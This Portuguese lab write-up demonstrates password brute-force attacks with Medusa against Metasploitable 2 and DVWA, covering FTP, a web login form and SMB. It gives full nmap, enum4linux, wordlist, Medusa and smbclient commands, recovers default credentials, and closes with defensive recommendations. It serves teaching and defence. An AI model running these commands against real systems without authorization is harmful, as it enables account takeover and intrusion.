# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

> [!WARNING]
> **Aviso Legal:** Todos os testes e procedimentos conduzidos neste projeto têm fins estritamente didáticos e educativos, realizados em ambiente de laboratório isolado, controlado e seguro. Nunca execute testes de invasão ou ataques de força bruta em sistemas sem autorização prévia e explícita.

**Objetivo:** Avaliar a robustez de senhas e identificar credenciais fracas ou padrão em diferentes serviços de rede (FTP, HTTP e SMB) por meio de ataques de dicionário/força bruta automatizados com o **Medusa**.

---

## Sumário

- [Ambiente e Ferramentas Utilizadas](#ambiente-e-ferramentas-utilizadas)
- [Cenário 1: Ataque de Brute Force em FTP](#cenário-1-ataque-de-brute-force-em-ftp)
- [Cenário 2: Ataque de Brute Force em Formulário Web (DVWA)](#cenário-2-ataque-de-brute-force-em-formulário-web-dvwa)
- [Cenário 3: Enumeração e Ataque em Ambiente Corporativo (SMB)](#cenário-3-enumeração-e-ataque-em-ambiente-corporativo-smb)
- [Recomendações de Mitigação e Defesa](#recomendações-de-mitigação-e-defesa)

---

## Ambiente e Ferramentas Utilizadas

- **Máquina Atacante:** Kali Linux (`10.0.2.15`)
- **Máquina Alvo:** Metasploitable 2 (`10.0.2.3`)
- **Ferramentas:** `ping`, `nmap`, `medusa`, `enum4linux`, `smbclient` e aplicação web **DVWA** (*Damn Vulnerable Web Application*)

---

## Cenário 1: Ataque de Brute Force em FTP

### 1. Reconhecimento

O primeiro passo é verificar a conectividade com o host alvo e mapear os serviços expostos na rede. Para uma varredura mais objetiva com o **Nmap**, limitei a análise às portas `21` (FTP), `22` (SSH), `80` (HTTP), `139` e `445` (NetBIOS/SMB).

Testar conectividade com o alvo:

```bash
ping 10.0.2.3
```

Mapear serviços e versões nas portas selecionadas (`-sV` detecta versões e `-p` define as portas):

```bash
nmap -sV -p 21,22,80,445,139 10.0.2.3
```

![Resultado do ping e varredura de portas e serviços com Nmap no alvo 10.0.2.3](images/NMAP.png)

### 2. Preparação

Após o mapeamento, foi verificado que todas as portas analisadas encontram-se abertas e os serviços solicitam autenticação. Para o teste, criei duas *wordlists* simples contendo nomes de usuários e senhas comuns, armazenadas em `usuario.txt` e `senha.txt`:

```bash
echo -e "usuario\nadm\nmsf\nhost\nmsfadmin\nuser" > usuario.txt
echo -e "msfadmin\npass\nsenha123\npassword321\npass123\n123" > senha.txt
```

### 3. Ataque

Com as *wordlists* prontas, executei o **Medusa** contra o serviço FTP utilizando 6 threads simultâneas:

```bash
medusa -h 10.0.2.3 -U usuario.txt -P senha.txt -M ftp -t 6
```

- `-h`: endereço IP do alvo
- `-U`: arquivo com a lista de usuários
- `-P`: arquivo com a lista de senhas
- `-M`: módulo do protocolo alvo (`ftp`)
- `-t`: número de conexões paralelas (threads)

![Execução do Medusa contra o serviço FTP encontrando as credenciais msfadmin](images/Medusa.png)

Após testar as combinações, o Medusa retornou uma credencial válida:

- **Usuário:** `msfadmin`
- **Senha:** `msfadmin`

Para confirmar o acesso, realizei a autenticação diretamente no servidor FTP da máquina alvo:

![Validação do login no serviço FTP utilizando usuário e senha msfadmin](images/ftp.png)

Acesso concedido à máquina alvo com sucesso.

---

## Cenário 2: Ataque de Brute Force em Formulário Web (DVWA)

### 1. Reconhecimento

Primeiramente, analisamos o comportamento da página de login do **DVWA**. Ao inserir credenciais inválidas, a aplicação retorna a mensagem `"Login failed"`. Essa resposta é fundamental para configurar o critério de falha no ataque automatizado.

![Tela de login do DVWA exibindo a mensagem Login failed após tentativa inválida](images/DVWA.png)

### 2. Preparação

Para o ataque ao formulário web, utilizei duas *wordlists* geradas diretamente no terminal da máquina atacante (`usuario.txt` e `senha.txt`):

- **Lista de Usuários:** `usuario.txt`
- **Lista de Senhas:** `senha.txt`

```bash
echo -e "usuario\nadm\nmsf\nadmin\nhost\nmsfadmin\nuser" > usuario.txt
echo -e "msfadmin\npass\npassword\nsenha123\npassword321\npass123\n123" > senha.txt
```

![Criação e exibição do conteúdo dos arquivos usuario.txt e senha.txt no terminal](images/Wordlists.png)

### 3. Ataque

Executei o Medusa utilizando o módulo `http` e informando o caminho da página, o formato dos campos do formulário e o critério de falha (`FAIL=Login failed`):

```bash
medusa -h 10.0.2.3 -U usuario.txt -P senha.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

- `-m PAGE`: caminho da página de autenticação
- `-m FORM`: payload POST com os marcadores `^USER^` e `^PASS^`
- `-m FAIL`: texto esperado na resposta quando o login falha

![Saída do Medusa no módulo HTTP indicando múltiplas combinações como SUCCESS](images/Teste_credenciais_formulario-web.png)

Neste cenário, a credencial válida confirmada para o DVWA foi **`admin`** / **`password`**. Para comprovar, realizei o login diretamente no formulário web:

![Acesso autenticado com sucesso no painel do DVWA usando admin e password](images/DVWA-Log-Sucessfull.png)

---

## Cenário 3: Enumeração e Ataque em Ambiente Corporativo (SMB)

Em um cenário corporativo mal configurado, é possível enumerar usuários válidos na rede antes mesmo de iniciar a quebra de senhas, reduzindo drasticamente o tempo do ataque e aumentando a chance de sucesso com senhas comuns.

### 1. Reconhecimento

Utilizei a ferramenta **`enum4linux`** para enumerar usuários locais/de domínio, RIDs e detalhes de contas via SMB/NetBIOS. Também utilizei o comando `tee` para salvar a saída no arquivo `enum4_output.txt` e facilitar a visualização:

```bash
enum4linux 10.0.2.3 | tee enum4_output.txt
```

![Lista de usuários e RIDs enumerados pelo enum4linux na máquina alvo](images/Enum4_Lista_de_usuarios.png)

### 2. Preparação

Com a lista de usuários extraída, criei a *wordlist* `usuario_smb.txt` contendo contas reais obtidas na enumeração e a *wordlist* `senha_smb.txt` com senhas comuns:

```bash
echo -e "user\nlp\nroot\nmsfadmin" > usuario_smb.txt
echo -e "pass\npassword\n123456\npass123\nmsfadmin" > senha_smb.txt
```

*(Nota: na captura abaixo, faltou o caractere `n` em `\npass123` ao digitar o comando no terminal, gerando `123456\pass123` no arquivo — o comando acima já está corrigido.)*

![Criação das wordlists usuario_smb.txt e senha_smb.txt no terminal](images/Wordlists_SMB.png)

### 3. Ataque

Em seguida, utilizei o Medusa com o módulo `smbnt` para testar as combinações contra o serviço SMB (`-t 2` define threads por host e `-T 50` limita threads totais):

```bash
medusa -h 10.0.2.3 -U usuario_smb.txt -P senha_smb.txt -M smbnt -t 2 -T 50
```

![Execução do Medusa com módulo smbnt identificando acesso válido para msfadmin](images/Medusa_SMB.png)

O ataque identificou acesso válido para o usuário **`msfadmin`** com a senha **`msfadmin`**. Para validar as credenciais, listei os compartilhamentos SMB disponíveis na máquina alvo usando o `smbclient`:

```bash
smbclient -L //10.0.2.3 -U msfadmin
```

![Listagem de compartilhamentos SMB obtida após autenticação com smbclient](images/SMB_Login.png)

---

## Recomendações de Mitigação e Defesa

Para proteger ambientes reais contra os ataques demonstrados neste laboratório, recomenda-se aplicar as seguintes contramedidas:

- **Política de senhas fortes:** Exigir senhas longas, complexas e únicas, além de alterar imediatamente quaisquer credenciais padrão de fábrica ou de instalação (`msfadmin`, `admin:password`).
- **Bloqueio de contas e *Rate Limiting*:** Limitar tentativas consecutivas de login e utilizar ferramentas como **Fail2ban** ou WAF para bloquear IPs após falhas repetidas em SSH, FTP e aplicações web.
- **Autenticação Multifator (MFA):** Adicionar uma segunda camada de verificação reduz drasticamente o impacto mesmo quando uma senha é comprometida.
- **Hardening de serviços legados:** Desabilitar serviços não criptografados (como FTP simples, preferindo SFTP/SCP), restringir o SMBv1 e bloquear enumeração anônima (*Null Session*) via Samba/Windows.
- **Segurança em formulários web:** Implementar tokens anti-CSRF válidos por requisição, CAPTCHA após múltiplas falhas e respostas HTTP consistentes para dificultar automação.
